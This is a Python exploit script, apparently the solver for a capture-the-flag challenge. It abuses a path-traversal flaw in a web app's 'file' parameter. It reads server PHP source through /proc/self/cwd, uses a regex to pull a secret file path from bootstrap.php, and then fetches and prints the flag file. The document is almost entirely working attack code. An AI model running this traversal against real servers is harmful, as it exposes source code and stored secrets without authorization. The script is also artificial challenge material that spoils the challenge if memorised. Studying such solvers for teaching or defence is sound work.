#!/usr/bin/env python3

import json
import re
import sys
from pathlib import Path

import requests


TRAVERSAL = "../../../../../../../"

def fetch(base_url: str, path: str) -> str:
    response = requests.get(base_url, params={"file": path}, timeout=10)
    response.raise_for_status()
    return response.text


def main() -> int:
    config_path = Path(sys.argv[1]) if len(sys.argv) > 1 else Path(__file__).with_name("config.json")
    with config_path.open("r", encoding="utf-8") as handle:
        base_url = json.load(handle)["base_url"]

    try:
        index_source = fetch(base_url, f"{TRAVERSAL}proc/self/cwd/index.php")
        assert "bootstrap.php" in index_source, "bootstrap.php not referenced in index.php"

        bootstrap_source = fetch(base_url, f"{TRAVERSAL}proc/self/cwd/bootstrap.php")
        match = re.search(r"['\"]secret_information['\"]\s*=>\s*['\"]([^'\"]+)['\"]", bootstrap_source)
        assert match, "flag path not found in bootstrap.php"

        flag_path = match.group(1)
        assert flag_path.endswith("flag.txt"), "unexpected flag path in bootstrap.php"

        flag = fetch(base_url, f"{TRAVERSAL}{flag_path}").strip()
        assert re.fullmatch(r"FLAG\{[^}]+\}", flag), "invalid flag"
    except requests.RequestException as e:
        print(e, file=sys.stderr)
        return 1

    print(flag)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
